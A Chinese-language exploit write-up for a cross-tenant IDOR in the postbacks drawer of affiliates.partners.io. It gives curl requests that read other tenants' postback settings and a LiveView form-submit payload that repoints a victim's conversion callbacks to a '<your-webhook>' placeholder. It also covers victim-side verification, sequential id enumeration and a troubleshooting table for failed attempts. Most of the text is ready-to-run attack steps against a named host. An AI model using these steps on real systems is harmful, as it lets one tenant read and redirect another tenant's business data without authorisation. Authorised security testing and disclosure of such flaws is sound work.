# affiliates.partners.io：postbacks 抽屉 ?selected= 跨租户 IDOR（读 + 写）

## 指纹与前提
- 后台：`/affiliate/dashboard/postbacks`，Phoenix LiveView（SSR 首屏 + `phx-submit` 走 WebSocket）。
- 登录态 cookie：`affiliate_session_v4`（Plug 签名会话）。
- 前置：任意一个**已审批**的联盟/代理账号；受害记录用第二个自控账号制造。
- `postback` 记录 id 为全局递增整数。

## 1. 跨租户读
```bash
# A = 验证者自己的联盟会话；<B_PID> = 另一个租户的 postback id
curl -sS --noproxy '*' \
  -b 'affiliate_session_v4=<A 的会话>' \
  'https://affiliates.partners.io/affiliate/dashboard/postbacks?selected=<B_PID>' \
  -o A_sel.html
```
判据：
- HTTP 200，整页约 70KB；
- 表格行仍只列 A 自己的 postback（所以 `<B_PID>` 不在 A 的列表里）；
- 但抽屉表单预填了他人的值：
```html
<input name="postback[url]" value="https://<your-webhook>/...?m=<B 的唯一 marker>">
```
即 `selected` 参数按主键直接取记录，未加当前联盟作用域。

## 2. 跨租户写（LiveView 表单）
直接向服务器 POST 普通表单不会触发保存，必须由浏览器发出 LiveView 事件。

用 Playwright/Chromium 打开与步骤 1 相同的 URL（带 A 的 cookie），等 LiveView WebSocket 连上（页面有 `phx-` 属性），修改抽屉里的 `postback[url]` 为验证者 webhook（带唯一 marker），然后点击保存/提交。

手工构造事件时等价负载为：
```
event: form
type: submit
value: postback%5Burl%5D=https%3A%2F%2F<your-webhook>%2F...%3Fm%3D<A marker>&postback%5Bstatus%5D=true
```
成功回包：
```json
{"status":"ok","response":{}}
```
随后服务端 `live_patch` 回 `?selected=<B_PID>`。

## 3. 受害者回读（判定闭环）
```bash
# 用 B 自己的会话，不能复用 A 的 cookie
curl -sS --noproxy '*' \
  -b 'affiliate_session_v4=<B 的会话>' \
  'https://affiliates.partners.io/affiliate/dashboard/postbacks' \
  -o B_postbacks.html
```
判据：
- B 的 row0 变成 `Postback for deposit https://<your-webhook>/...?m=<A marker> Enabled`；
- B 原来的 marker 在整页出现 **0 次**；
- 同一时间 A 自己的对应行仍是 `...?m=<A own marker>`（证明不是"两边共用一行"）。
三条齐 → 跨租户写成立。

## 4. id 枚举（只读排查）
id 全局递增，可按 `selected=82760..82780` 顺序 GET，看抽屉 `postback[url]` 是否被预填出非空值来判定他人记录存在性。该操作只读，但每个 id 返回整页（约 50–70KB），注意限速。

## 影响
- 将他租户的转化回调（deposit / registration / FTD 等）改指到验证者 webhook，之后该品牌的转化数据会持续 POST 到验证者端点。
- 回调配置（url/status）跨租户可读，暴露合作方与业务结构。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| curl POST 无反应/无 phx_reply | LiveView 只认 WebSocket 事件，必须真实浏览器 |
| 302/登录页 | `affiliate_session_v4` 缺失或已失效 |
| 抽屉为空 / 404 | `selected` 指向不存在的 id |
| 抽屉显示的是自己的记录 | 目标已修复，服务端按当前联盟过滤 → 放弃 |
| 保存后 B 的行没变 | 事件值里 `postback[status]` 未带、或前端校验拦下（url 必须 http(s)） |